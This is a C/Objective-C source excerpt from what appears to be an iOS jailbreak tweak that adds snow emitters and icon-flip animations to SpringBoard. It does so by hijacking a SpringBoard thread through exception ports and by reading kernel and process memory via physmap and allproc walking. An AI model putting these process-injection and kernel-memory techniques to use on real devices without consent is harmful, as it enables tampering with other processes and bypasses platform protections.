        if (lsm && rc_responds(&s, lsm, rc_sell("lockScreenViewController")))
            lsvc = rc_msg(&s, lsm, "lockScreenViewController",0,0,0,0,0);
        if (!lsvc && lsm && rc_responds(&s, lsm, rc_sell("coverSheetViewController")))
            lsvc = rc_msg(&s, lsm, "coverSheetViewController",0,0,0,0,0);
        if (lsvc && rc_responds(&s, lsvc, rc_sell("view")))
            lview = rc_msg(&s, lsvc, "view", 0,0,0,0,0);
        if (lview && rc_responds(&s, lview, rc_sell("window")))
            lwin = rc_msg(&s, lview, "window", 0,0,0,0,0);
        if (lwin) llayer = rc_msg(&s, lwin, "layer", 0,0,0,0,0);
        NSLog(@"[rc] snow: lock cls=%#llx mgr=%#llx svc=%#llx view=%#llx "
              "win=%#llx layer=%#llx", lockCls, lsm, lsvc, lview, lwin, llayer);
        int64_t Wl = 0;
        if (llayer) {
            rc_msg(&s, llayer, "bounds", 0,0,0,0,0);
            rc_session_call(&s, rectWGetFn, NULL, 0, 8000);
            Wl = (int64_t)rc_session_call(&s, lroundFn, NULL, 0, 8000);
        }
        if (Wl < 200 || Wl > 2000) Wl = W;
        NSLog(@"[rc] snow: lock layer width=%lld", (long long)Wl);
        if (llayer && llayer != layer) {
            uint64_t em2 = rc_msg(&s, emCls, "alloc", 0,0,0,0,0);
            em2 = em2 ? rc_msg(&s, em2, "init", 0,0,0,0,0) : 0;
            if (em2) {
                if (shapeStr) rc_msg(&s, em2, "setEmitterShape:", 1, shapeStr,
                                     0, 0, 0);
                double sz2[2] = { (double)Wl * 0.9, 0.0 };
                sh_spill(&s, setjmpFn, SBS(offSize), sz2, sizeof(sz2));
                uint64_t v = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                    valCls, rc_sell("valueWithBytes:objCType:"), SBS(offSize),
                    SBS(offTypeSize)}, 4, 8000);
                if (v) {
                    rc_session_call(&s, g_rcMsgSend,
                        (uint64_t[]){v, rc_sell("sizeValue")}, 2, 8000);
                    rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                        em2, rc_sell("setEmitterSize:")}, 2, 8000);
                }
                double pt2[2] = { (double)Wl * 0.5, 0.0 };
                sh_spill(&s, setjmpFn, SBS(offPoint), pt2, sizeof(pt2));
                uint64_t v2 = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                    valCls, rc_sell("valueWithBytes:objCType:"), SBS(offPoint),
                    SBS(offTypePoint)}, 4, 8000);
                if (v2) {
                    rc_session_call(&s, g_rcMsgSend,
                        (uint64_t[]){v2, rc_sell("pointValue")}, 2, 8000);
                    rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                        em2, rc_sell("setEmitterPosition:")}, 2, 8000);
                }
                if (cellArr) rc_msg(&s, em2, "setEmitterCells:", 1, cellArr,
                                    0,0,0);
                if (nameStr) rc_msg(&s, em2, "setName:", 1, nameStr, 0,0,0);
                rc_msg(&s, llayer, "addSublayer:", 1, em2, 0,0,0);
                [ud setObject:@((unsigned long long)em2)
                       forKey:@"SHLockLayerAddr"];
                NSLog(@"[rc] snow: lock emitter installed %#llx", em2);
            }
        }
        [ud synchronize];
    }

    // dock emitter (Stella homescreenDockEnabled: snow inside the dock bar)
    if (dockSnow && mgr) {
        uint64_t dockView = 0;
        if (rc_responds(&s, mgr, rc_sell("dockListView")))
            dockView = rc_msg(&s, mgr, "dockListView", 0,0,0,0,0);
        uint64_t dockLayer = dockView ? rc_msg(&s, dockView, "layer", 0,0,0,0,0) : 0;
        int64_t Wd = 0;
        if (dockView) {
            rc_msg(&s, dockView, "bounds", 0,0,0,0,0);
            rc_session_call(&s, rectWGetFn, NULL, 0, 8000);
            Wd = (int64_t)rc_session_call(&s, lroundFn, NULL, 0, 8000);
        }
        NSLog(@"[rc] snow: dock view=%#llx layer=%#llx Wd=%lld",
              dockView, dockLayer, (long long)Wd);
        if (dockLayer && Wd > 40 && Wd < 2000) {
            uint64_t em3 = rc_msg(&s, emCls, "alloc", 0,0,0,0,0);
            em3 = em3 ? rc_msg(&s, em3, "init", 0,0,0,0,0) : 0;
            if (em3) {
                if (shapeStr) rc_msg(&s, em3, "setEmitterShape:", 1, shapeStr,
                                     0, 0, 0);
                double sz[2] = { (double)Wd, 0.0 };
                sh_spill(&s, setjmpFn, SBS(offSize), sz, sizeof(sz));
                uint64_t v = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                    valCls, rc_sell("valueWithBytes:objCType:"), SBS(offSize),
                    SBS(offTypeSize)}, 4, 8000);
                if (v) {
                    rc_session_call(&s, g_rcMsgSend,
                        (uint64_t[]){v, rc_sell("sizeValue")}, 2, 8000);
                    rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                        em3, rc_sell("setEmitterSize:")}, 2, 8000);
                }
                double pt[2] = { (double)Wd * 0.5, 0.0 };
                sh_spill(&s, setjmpFn, SBS(offPoint), pt, sizeof(pt));
                uint64_t v2 = rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                    valCls, rc_sell("valueWithBytes:objCType:"), SBS(offPoint),
                    SBS(offTypePoint)}, 4, 8000);
                if (v2) {
                    rc_session_call(&s, g_rcMsgSend,
                        (uint64_t[]){v2, rc_sell("pointValue")}, 2, 8000);
                    rc_session_call(&s, g_rcMsgSend, (uint64_t[]){
                        em3, rc_sell("setEmitterPosition:")}, 2, 8000);
                }
                if (cellArr) rc_msg(&s, em3, "setEmitterCells:", 1, cellArr,
                                    0,0,0);
                if (nameStr) rc_msg(&s, em3, "setName:", 1, nameStr, 0,0,0);
                rc_msg(&s, dockLayer, "addSublayer:", 1, em3, 0,0,0);
                [ud setObject:@((unsigned long long)em3)
                       forKey:@"SHDockLayerAddr"];
                NSLog(@"[rc] snow: dock emitter installed %#llx", em3);
            }
        }
        [ud synchronize];
    }
    rc = 0;
out_sess:
    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
#undef SBS
    return rc;
}

int rc_run_snow(int action)
{
    NSLog(@"[rc] BUILD snowhelper-6-probe %s %s (%s)", __DATE__, __TIME__,
          action == 0 ? "apply" : "stop");
    {
        NSString *ver = [NSString stringWithFormat:@"snowhelper-6-probe %s %s\n",
                                                   __DATE__, __TIME__];
        [[ver dataUsingEncoding:NSUTF8StringEncoding]
            writeToFile:[NSHomeDirectory()
                stringByAppendingPathComponent:@"Documents/probe-ver.txt"]
             atomically:YES];
    }
    rc_probe_physmap_v1(0);
    int r = rc_run_snow_action(action);
    NSLog(@"[rc] snow: rc_run_snow finished r=%d", r);
    return r;
}

static int __attribute__((unused)) rc_run_old_v2d(void (^progress)(NSInteger stage))
{
    int ok = 0;
    NSLog(@"[rc] BUILD v2d-5 %s %s", __DATE__, __TIME__);
    NSLog(@"[rc] icons start");
    // Probe-only: run the self physmap/exec-page test immediately, without
    // touching allproc (SpringBoard lookup panics in KRW read on some boots).
    rc_probe_physmap_v1(0);
    NSLog(@"[rc] probe-only build (v2d, no sb walk): done");
    if (progress) progress(3);
    return 0;
    jbinfo_initialize_boot_constants();
    if (progress) progress(0);

    uint64_t proc = rc_cached_sb_proc();
    BOOL fromCache = proc != 0;
    if (proc) {
        NSLog(@"[rc] icons: SpringBoard proc from cache=%#llx", proc);
    } else {
        proc = rc_proc_by_name("SpringBoard");
    }
    if (!proc) {
        NSLog(@"[rc] icons: SpringBoard not found");
        return -1;
    }
    uint64_t task = 0, thread = 0, tro = 0;
    uint32_t pid = 0;
    int n = 0;
    for (int attempt = 0; attempt < 2; attempt++) {
        task = proc_task(proc);
        pid = rc32_safe(proc +
            (koffsetof(proc, pid) ? koffsetof(proc, pid) : 0x60));
        uint64_t threads[16];
        n = rc_task_threads2(task, threads, 16);
        thread = n > 0 ? threads[0] : 0;
        tro = thread ? rc_tro_of(thread) : 0;
        NSLog(@"[rc] icons: proc=%#llx task=%#llx pid=%u threads=%d tro=%#llx",
              proc, task, pid, n, tro);
        if (n >= 1 && tro) {
            rc_store_sb_proc(proc, (int32_t)pid);
            break;
        }
        if (!fromCache) break;
        NSLog(@"[rc] icons: cached SpringBoard proc is stale; walking allproc");
        [[NSFileManager defaultManager] removeItemAtPath:rc_sb_cache_path()
                                                   error:NULL];
        fromCache = NO;
        proc = rc_proc_by_name("SpringBoard");
        if (!proc) {
            NSLog(@"[rc] icons: SpringBoard not found after cache drop");
            return -1;
        }
    }
    if (n < 1 || !tro) return -1;

    rc_probe_physmap_v1(proc);
    NSLog(@"[rc] probe-only build: stopping before RemoteCall");
    if (progress) progress(3);
    return 0;

    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "difftime");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    uint64_t objcGetClassFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_getClass");
    uint64_t selRegFn =
        (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "sel_registerName");
    if (!g_rcMsgSend || !mallocFn || !memsetFn || !setjmpFn || !difftimeFn ||
        !atofFn || !objcGetClassFn || !selRegFn) {
        return -1;
    }

    void *easeSym = dlsym(RTLD_DEFAULT, "kCAMediaTimingFunctionEaseInEaseOut");
    uint64_t easeName = easeSym ? *(uint64_t *)easeSym : 0;
    if (!easeName) {
        void *linSym = dlsym(RTLD_DEFAULT, "kCAMediaTimingFunctionLinear");
        easeName = linSym ? *(uint64_t *)linSym : 0;
    }

    uint64_t arrCls = rc_nsclass("NSArray");
    uint64_t numCls = rc_nsclass("NSNumber");
    uint64_t animCls = rc_nsclass("CAKeyframeAnimation");
    uint64_t timingCls = rc_nsclass("CAMediaTimingFunction");
    uint64_t strCls = rc_nsclass("NSString");
    if (!arrCls || !numCls || !animCls || !timingCls || !strCls) {
        NSLog(@"[rc] icons: class resolution failed");
        return -1;
    }

    // Remote table: key path, animation key, numeric strings, period strings,
    // class + selector names, perspective CATransform3D.
    char table[RC_TABLE_MAX] = {0};
    size_t len = 0;
    size_t offKeyPath = len;
    strcpy(table + len, "transform.rotation.y");
    len += sizeof("transform.rotation.y");
    size_t offKeyFlip = len;
    strcpy(table + len, "rcflip"); len += sizeof("rcflip");
    size_t offNumZero = len;
    strcpy(table + len, "0"); len += sizeof("0");
    size_t offNumOne = len;
    strcpy(table + len, "1"); len += sizeof("1");
    size_t offNumPos = len;
    strcpy(table + len, "1.5707963267948966");
    len += sizeof("1.5707963267948966");
    size_t offNumNeg = len;
    strcpy(table + len, "-1.5707963267948966");
    len += sizeof("-1.5707963267948966");
    size_t offNumHalf = len;
    strcpy(table + len, "0.008"); len += sizeof("0.008");
    size_t offNumHalfEps = len;
    strcpy(table + len, "0.0081"); len += sizeof("0.0081");
    size_t offNumFull = len;
    strcpy(table + len, "0.016"); len += sizeof("0.016");
    size_t offP0 = len;
    strcpy(table + len, "37"); len += sizeof("37");
    size_t offP1 = len;
    strcpy(table + len, "47"); len += sizeof("47");
    size_t offP2 = len;
    strcpy(table + len, "59"); len += sizeof("59");
    size_t offP3 = len;
    strcpy(table + len, "71"); len += sizeof("71");
    size_t offP4 = len;
    strcpy(table + len, "83"); len += sizeof("83");
    size_t offD0 = len;
    strcpy(table + len, "-1.5"); len += sizeof("-1.5");
    size_t offD1 = len;
    strcpy(table + len, "-3"); len += sizeof("-3");
    size_t offD2 = len;
    strcpy(table + len, "-5"); len += sizeof("-5");
    size_t offD3 = len;
    strcpy(table + len, "-7"); len += sizeof("-7");
    size_t offD4 = len;
    strcpy(table + len, "-10"); len += sizeof("-10");
    size_t offD5 = len;
    strcpy(table + len, "-13"); len += sizeof("-13");
    size_t offD6 = len;
    strcpy(table + len, "-17"); len += sizeof("-17");
    size_t offD7 = len;
    strcpy(table + len, "-21"); len += sizeof("-21");
    size_t offStrCtrl = len;
    strcpy(table + len, "SBIconController"); len += sizeof("SBIconController");
    size_t offSelShared = len;
    strcpy(table + len, "sharedInstance"); len += sizeof("sharedInstance");
    size_t offSelIconMgr = len;
    strcpy(table + len, "iconManager"); len += sizeof("iconManager");
    size_t offSelRootList = len;
    strcpy(table + len, "currentRootIconList");
    len += sizeof("currentRootIconList");
    size_t offSelRootListAt = len;
    strcpy(table + len, "rootIconListAtIndex:");
    len += sizeof("rootIconListAtIndex:");
    size_t offSelDockList = len;
    strcpy(table + len, "dockListView"); len += sizeof("dockListView");
    size_t offSelVisIcons = len;
    strcpy(table + len, "visibleIcons"); len += sizeof("visibleIcons");
    size_t offSelIcons = len;
    strcpy(table + len, "icons"); len += sizeof("icons");
    size_t offSelViewForIcon = len;
    strcpy(table + len, "iconViewForIcon:"); len += sizeof("iconViewForIcon:");
    size_t offSelDispViewForIcon = len;
    strcpy(table + len, "displayedIconViewForIcon:");
    len += sizeof("displayedIconViewForIcon:");
    size_t offSelImgView = len;
    strcpy(table + len, "_iconImageView"); len += sizeof("_iconImageView");
    size_t offSelIconViews = len;
    strcpy(table + len, "iconViews"); len += sizeof("iconViews");
    size_t offSelVisIconViews = len;
    strcpy(table + len, "visibleIconViews"); len += sizeof("visibleIconViews");
    len = (len + 7) & ~(size_t)7;
    size_t offPersp = len; len += 128;
    if (len > RC_TABLE_MAX) return -1;

    double persp[16] = {0};
    persp[0] = 1.0; persp[5] = 1.0; persp[10] = 1.0; persp[15] = 1.0;
    persp[11] = -1.0 / 500.0;   // m34 perspective
    memcpy(table + offPersp, persp, sizeof(persp));

    int spills = (int)((len + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
    NSLog(@"[rc] icons: table=%zu bytes spills=%d", len, spills);

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) {
        NSLog(@"[rc] icons: session start failed");
        return -1;
    }
    if (progress) progress(1);

    uint64_t buf = rc_session_call(&s, mallocFn, (uint64_t[]){0x400}, 1, 8000);
    NSLog(@"[rc] icons: remote buf=%#llx", buf);
    if (!buf) goto out;
    rc_session_call(&s, memsetFn, (uint64_t[]){buf, 0, 0x400}, 3, 8000);
    for (int i = 0; i < spills; i++) {
        uint64_t data[10] = {0};
        size_t chunk = len - (size_t)i * RC_SPILL_BYTES;
        if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
        memcpy(data, table + (size_t)i * RC_SPILL_BYTES, chunk);
        rc_session_call_data(&s, setjmpFn,
            (uint64_t[]){buf + (uint64_t)i * RC_SPILL_STRIDE}, 1, data, 10,
            8000);
    }

    uint64_t clsCtrl = rc_session_call(&s, objcGetClassFn,
        (uint64_t[]){buf + offStrCtrl}, 1, 8000);
    NSLog(@"[rc] icons: SBIconController=%#llx", clsCtrl);
    if (!clsCtrl) goto out;

    uint64_t selShared = 0, selIconMgr = 0, selRootList = 0, selRootListAt = 0;
    uint64_t selDockList = 0, selVisIcons = 0, selIcons = 0;
    uint64_t selViewForIcon = 0, selDispViewForIcon = 0, selImgView = 0;
    uint64_t selIconViews = 0, selVisIconViews = 0;
    struct { size_t off; uint64_t *dst; } selTab[] = {
        { offSelShared, &selShared },
        { offSelIconMgr, &selIconMgr },
        { offSelRootList, &selRootList },
        { offSelRootListAt, &selRootListAt },
        { offSelDockList, &selDockList },
        { offSelVisIcons, &selVisIcons },
        { offSelIcons, &selIcons },
        { offSelViewForIcon, &selViewForIcon },
        { offSelDispViewForIcon, &selDispViewForIcon },
        { offSelImgView, &selImgView },
        { offSelIconViews, &selIconViews },
        { offSelVisIconViews, &selVisIconViews },
    };
    for (size_t i = 0; i < sizeof(selTab) / sizeof(selTab[0]); i++) {
        *selTab[i].dst = rc_session_call(&s, selRegFn,
            (uint64_t[]){buf + selTab[i].off}, 1, 8000);
    }
    NSLog(@"[rc] icons: sels shared=%#llx mgr=%#llx root=%#llx rootAt=%#llx "
          "dock=%#llx vis=%#llx icons=%#llx view=%#llx disp=%#llx img=%#llx "
          "views=%#llx vviews=%#llx", selShared, selIconMgr, selRootList,
          selRootListAt, selDockList, selVisIcons, selIcons, selViewForIcon,
          selDispViewForIcon, selImgView, selIconViews, selVisIconViews);
    if (!selShared || !selIconMgr) goto out;

    uint64_t ctrl = rc_msg_sel(&s, clsCtrl, selShared, 0, 0, 0, 0, 0,
                               "sharedInstance");
    if (!ctrl) {
        NSLog(@"[rc] icons: sharedInstance nil");
        goto out;
    }
    uint64_t mgr = 0;
    if (rc_responds(&s, ctrl, selIconMgr)) {
        mgr = rc_msg_sel(&s, ctrl, selIconMgr, 0, 0, 0, 0, 0, "iconManager");
    }
    NSLog(@"[rc] icons: ctrl=%#llx manager=%#llx", ctrl, mgr);
    if (!mgr) goto out;

    // Collect page list views + dock list view.  Every remote call blocks
    // SpringBoard's main thread, so the 12 s watchdog slice budget is checked
    // here too (web of pages: this phase used to run > 20 s without a pause
    // and watchdogd respringed SpringBoard).
    double sliceStart = rc_mono_now();
    struct { uint64_t list; uint64_t icons; uint64_t views; uint64_t count;
             int page; } lists[10];
    int nlists = 0;
    memset(lists, 0, sizeof(lists));
    if (selRootListAt && rc_responds(&s, mgr, selRootListAt)) {
        for (int pi = 0; pi < 8; pi++) {
            uint64_t l = rc_msg_sel(&s, mgr, selRootListAt, 1, (uint64_t)pi,
                                    0, 0, 0, "rootIconListAtIndex:");
            if (!s.havePending) goto out;
            if (!l) break;
            lists[nlists].list = l;
            lists[nlists].page = pi;
            nlists++;
            if (rc_mono_now() - sliceStart > RC_SLICE_SEC) {
                if (!rc_pause_slice(&s)) {
                    NSLog(@"[rc] icons: resume failed during page scan");
                    s.havePending = NO;
                    goto out;
                }
                sliceStart = rc_mono_now();
            }
        }
    }
    if (nlists == 0) {
        uint64_t rootList = 0;
        if (rc_responds(&s, mgr, selRootList)) {
            rootList = rc_msg_sel(&s, mgr, selRootList, 0, 0, 0, 0, 0,
                                  "currentRootIconList");
        } else if (rc_responds(&s, ctrl, selRootList)) {
            rootList = rc_msg_sel(&s, ctrl, selRootList, 0, 0, 0, 0, 0,
                                  "currentRootIconList");
        }
        if (rootList) {
            lists[nlists].list = rootList;
            lists[nlists].page = 0;
            nlists++;
        }
    }
    uint64_t dockList = 0;
    if (rc_responds(&s, mgr, selDockList)) {
        dockList = rc_msg_sel(&s, mgr, selDockList, 0, 0, 0, 0, 0,
                              "dockListView");
    } else if (rc_responds(&s, ctrl, selDockList)) {
        dockList = rc_msg_sel(&s, ctrl, selDockList, 0, 0, 0, 0, 0,
                              "dockListView");
    }
    if (dockList && nlists < 10) {
        lists[nlists].list = dockList;
        lists[nlists].page = -1;
        nlists++;
    }
    if (nlists == 0) {
        NSLog(@"[rc] icons: no icon lists");
        goto out;
    }

    uint64_t totalIcons = 0;
    BOOL selProbed = NO;
    BOOL hasIcons = NO, hasVisIcons = NO, hasViews = NO, hasVisViews = NO;
    for (int li = 0; li < nlists; li++) {
        uint64_t list = lists[li].list;
        uint64_t icons = 0, vis = 0, views = 0;
        uint64_t icnt = 0, vcnt = 0, vwcnt = 0;
        if (!selProbed) {
            selProbed = YES;
            hasIcons = selIcons && rc_responds(&s, list, selIcons);
            hasVisIcons = selVisIcons && rc_responds(&s, list, selVisIcons);
            hasViews = selIconViews && rc_responds(&s, list, selIconViews);
            hasVisViews = selVisIconViews &&
                rc_responds(&s, list, selVisIconViews);
            NSLog(@"[rc] icons: list sels icons=%d vis=%d views=%d vviews=%d",
                  hasIcons, hasVisIcons, hasViews, hasVisViews);
        }
        if (hasIcons) {
            icons = rc_msg_sel(&s, list, selIcons, 0, 0, 0, 0, 0, "icons");
            if (icons) icnt = rc_msg(&s, icons, "count", 0, 0, 0, 0, 0);
        }
        if (hasVisIcons) {
            vis = rc_msg_sel(&s, list, selVisIcons, 0, 0, 0, 0, 0,
                             "visibleIcons");
            if (vis) vcnt = rc_msg(&s, vis, "count", 0, 0, 0, 0, 0);
        }
        if (!icnt && vcnt) { icons = vis; icnt = vcnt; }
        if (hasViews) {
            views = rc_msg_sel(&s, list, selIconViews, 0, 0, 0, 0, 0,
                               "iconViews");
            if (views) vwcnt = rc_msg(&s, views, "count", 0, 0, 0, 0, 0);
        }
        if (!views && hasVisViews) {
            views = rc_msg_sel(&s, list, selVisIconViews, 0, 0, 0, 0, 0,
                               "visibleIconViews");
            if (views) vwcnt = rc_msg(&s, views, "count", 0, 0, 0, 0, 0);
        }
        lists[li].icons = icons;
        lists[li].views = views;
        lists[li].count = icnt;
        totalIcons += icnt;
        NSLog(@"[rc] icons: list[%d] page=%d list=%#llx icons=%#llx n=%llu "
              "vis=%#llx n=%llu views=%#llx n=%llu", li, lists[li].page, list,
              icons, icnt, vis, vcnt, views, vwcnt);
        if (!s.havePending) {
            NSLog(@"[rc] icons: session lost during list %d", li);
            goto out;
        }
        if (rc_mono_now() - sliceStart > RC_SLICE_SEC) {
            if (!rc_pause_slice(&s)) {
                NSLog(@"[rc] icons: resume failed during list scan");
                s.havePending = NO;
                goto out;
            }
            sliceStart = rc_mono_now();
        }
    }
    if (!totalIcons) {
        NSLog(@"[rc] icons: no icons found");
        goto out;
    }
    if (progress) progress(2);

    // Build shared numeric/array constants and the keyframe templates.
    uint64_t keyPath = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                              buf + offKeyPath, 0, 0, 0);
    uint64_t flipKey = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                              buf + offKeyFlip, 0, 0, 0);
    uint64_t timing = easeName ?
        rc_msg(&s, timingCls, "functionWithName:", 1, easeName, 0, 0, 0) : 0;
    if (!keyPath || !flipKey) goto out;

    struct { size_t off; uint64_t obj; } nums[] = {
        { offNumZero, 0 }, { offNumOne, 0 }, { offNumPos, 0 },
        { offNumNeg, 0 }, { offNumHalf, 0 }, { offNumHalfEps, 0 },
        { offNumFull, 0 },
    };
    for (size_t i = 0; i < sizeof(nums) / sizeof(nums[0]); i++) {
        rc_session_call(&s, atofFn, (uint64_t[]){buf + nums[i].off}, 1, 8000);
        nums[i].obj = rc_msg(&s, numCls, "numberWithDouble:", 0, 0, 0, 0, 0);
    }
    uint64_t zero = nums[0].obj, one = nums[1].obj, pos90 = nums[2].obj;
    uint64_t neg90 = nums[3].obj, half = nums[4].obj, halfEps = nums[5].obj;
    uint64_t full = nums[6].obj;
    if (!zero || !one || !pos90 || !neg90 || !half || !halfEps || !full) {
        NSLog(@"[rc] icons: number setup failed");
        goto out;
    }
    uint64_t valuesA = rc_msg_arr5(&s, arrCls, zero, pos90, neg90, zero, zero);
    uint64_t valuesB = rc_msg_arr5(&s, arrCls, zero, neg90, pos90, zero, zero);
    uint64_t keyTimes = rc_msg_arr5(&s, arrCls, zero, half, halfEps, full, one);
    if (!valuesA || !valuesB || !keyTimes) {
        NSLog(@"[rc] icons: array setup failed");
        goto out;
    }
    NSLog(@"[rc] icons: keyPath=%#llx flipKey=%#llx timing=%#llx zero=%#llx "
          "one=%#llx pos=%#llx neg=%#llx arrays=%#llx/%#llx/%#llx",
          keyPath, flipKey, timing, zero, one, pos90, neg90, valuesA, valuesB,
          keyTimes);

    uint64_t templates[5] = {0};
    int nTemplates = 0;
    size_t pOffs[5] = { offP0, offP1, offP2, offP3, offP4 };
    sliceStart = rc_mono_now();
    for (int t = 0; t < 5; t++) {
        uint64_t anim = rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                               keyPath, 0, 0, 0);
        if (!anim) break;
        rc_msg(&s, anim, "setValues:", 1, (t & 1) ? valuesB : valuesA, 0, 0, 0);
        rc_msg(&s, anim, "setKeyTimes:", 1, keyTimes, 0, 0, 0);
        rc_session_call(&s, atofFn, (uint64_t[]){buf + pOffs[t]}, 1, 8000);
        rc_msg(&s, anim, "setDuration:", 0, 0, 0, 0, 0);
        rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
        rc_msg(&s, anim, "setRepeatDuration:", 0, 0, 0, 0, 0);
        // No overall timing function: the keyframes are linear within the
        // brief flip window, matching an eased flip-in/flip-out visually;
        // an animation-wide ease curve would smear the 1.6% flip over seconds.
        if (!s.havePending) {
            NSLog(@"[rc] icons: session lost during template %d", t);
            break;
        }
        templates[nTemplates++] = anim;
        NSLog(@"[rc] icons: template %d anim=%#llx", t, anim);
        if (rc_mono_now() - sliceStart > RC_SLICE_SEC) {
            if (!rc_pause_slice(&s)) {
                NSLog(@"[rc] icons: resume failed during templates");
                s.havePending = NO;
                break;
            }
            sliceStart = rc_mono_now();
        }
    }
    if (!nTemplates) {
        NSLog(@"[rc] icons: no templates");
        goto out;
    }
    if (!s.havePending) goto out;

    uint64_t added = 0;
    BOOL sessionOK = YES;
    BOOL imgSelChecked = NO, haveImgSel = NO;
    size_t delayOffs[8] = { offD0, offD1, offD2, offD3, offD4, offD5, offD6,
                            offD7 };
    uint32_t rnd = (uint32_t)(mach_absolute_time() ^ (uint64_t)getpid() ^
                              (uint64_t)time(NULL));
    sliceStart = rc_mono_now();
    for (int li = 0; li < nlists && sessionOK; li++) {
        uint64_t list = lists[li].list, icons = lists[li].icons;
        uint64_t count = lists[li].count;
        if (!list || !icons || !count) continue;
        uint64_t viewsArr = 0;
        uint64_t vc = 0;
        if (lists[li].views) {
            vc = rc_msg(&s, lists[li].views, "count", 0, 0, 0, 0, 0);
        }
        if (vc >= count) viewsArr = lists[li].views;
        uint64_t viewSel = 0;
        const char *viewSelName = "";
        if (!viewsArr) {
            if (rc_responds(&s, list, selViewForIcon)) {
                viewSel = selViewForIcon;
                viewSelName = "iconViewForIcon:";
            } else if (rc_responds(&s, list, selDispViewForIcon)) {
                viewSel = selDispViewForIcon;
                viewSelName = "displayedIconViewForIcon:";
            }
            if (!viewSel) {
                NSLog(@"[rc] icons: list %d has no view accessor", li);
                continue;
            }
        }
        const char *tag = lists[li].page < 0 ? "dock" :
            (lists[li].page == 0 ? "page0" : lists[li].page == 1 ? "page1" :
             lists[li].page == 2 ? "page2" : "pageX");
        for (uint64_t i = 0; i < count && i < 64; i++) {
            uint64_t view = 0;
            if (viewsArr) {
                view = rc_msg(&s, viewsArr, "objectAtIndex:", 1, i, 0, 0, 0);
            } else {
                uint64_t icon = rc_msg(&s, icons, "objectAtIndex:", 1, i, 0,
                                       0, 0);
                if (!icon) continue;
                view = rc_msg_sel(&s, list, viewSel, 1, icon, 0, 0, 0,
                                  viewSelName);
            }
            if (!s.havePending) {
                NSLog(@"[rc] icons: session lost at %s icon %llu", tag, i);
                sessionOK = NO;
                break;
            }
            if (!view) continue;
            if (!imgSelChecked) {
                imgSelChecked = YES;
                haveImgSel = rc_responds(&s, view, selImgView) != 0;
                NSLog(@"[rc] icons: _iconImageView supported=%d", haveImgSel);
            }
            uint64_t img = 0;
            if (haveImgSel) {
                img = rc_msg_sel(&s, view, selImgView, 0, 0, 0, 0, 0,
                                 "_iconImageView");
            }
            uint64_t target = img ? img : view;
            uint64_t layer = rc_msg(&s, target, "layer", 0, 0, 0, 0, 0);
            if (!s.havePending) {
                NSLog(@"[rc] icons: session lost at %s icon %llu", tag, i);
                sessionOK = NO;
                break;
            }
            if (!layer) continue;
            uint64_t superlayer = rc_msg(&s, layer, "superlayer", 0, 0, 0, 0,
                                         0);
            if (superlayer) {
                rc_msg(&s, superlayer, "setSublayerTransform:", 1,
                       buf + offPersp, 0, 0, 0);
            }
            rnd = rnd * 1664525u + 1013904223u;
            int t = (int)((rnd >> 8) % (uint32_t)nTemplates);
            rnd = rnd * 1664525u + 1013904223u;
            int dj = (int)((rnd >> 8) & 7u);
            // First flip starts in 1.5..21 s (negative timeOffset delays the
            // repeating timeline); afterwards one flip per template period.
            rc_session_call(&s, atofFn, (uint64_t[]){buf + delayOffs[dj]}, 1,
                            8000);
            rc_msg(&s, templates[t], "setTimeOffset:", 0, 0, 0, 0, 0);
            rc_msg(&s, layer, "addAnimation:forKey:", 2, templates[t], flipKey,
                   0, 0);
            if (!s.havePending) {
                NSLog(@"[rc] icons: session lost at %s icon %llu", tag, i);
                sessionOK = NO;
                break;
            }
            added++;
            NSLog(@"[rc] icons: %s[%llu] view=%#llx img=%#llx layer=%#llx "
                  "super=%#llx tpl=%d delay=%d", tag, i, view, img, layer,
                  superlayer, t, dj);
            if (rc_mono_now() - sliceStart > RC_SLICE_SEC) {
                if (!rc_pause_slice(&s)) {
                    NSLog(@"[rc] icons: resume failed at %s icon %llu", tag, i);
                    s.havePending = NO;
                    sessionOK = NO;
                    break;
                }
                sliceStart = rc_mono_now();
            }
        }
    }
    ok = added > 0;
    if (ok && progress) progress(3);
    NSLog(@"[rc] icons: installed on %llu/%llu icons", added, totalIcons);

out:
    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    NSLog(@"[rc] icon flip done ok=%d", ok);
    return ok ? 0 : -1;
}


// ---- baitiao-4: physmap-local view-tree walk ------------------------------
// Each RemoteCall rc_msg costs ~0.5-1s on device (exception round trip) and
// eventually times out / drags SpringBoard into a respring, so searching the
// view tree remotely (baitiao-2/3) never reaches the grabber.  Instead walk
// the tree by reading SpringBoard memory directly through the kernel physmap
// (rc_pmb_ctx / rc_cyl_pread, same mechanism as the Cylinder code): isa
// comparison instead of isKindOfClass:, _subviews ivar + NSArray buffer reads
// instead of subviews/count/objectAtIndex:.  Zero remote calls during search;
// RemoteCall is only used afterwards to attach the corn view (~20 calls).
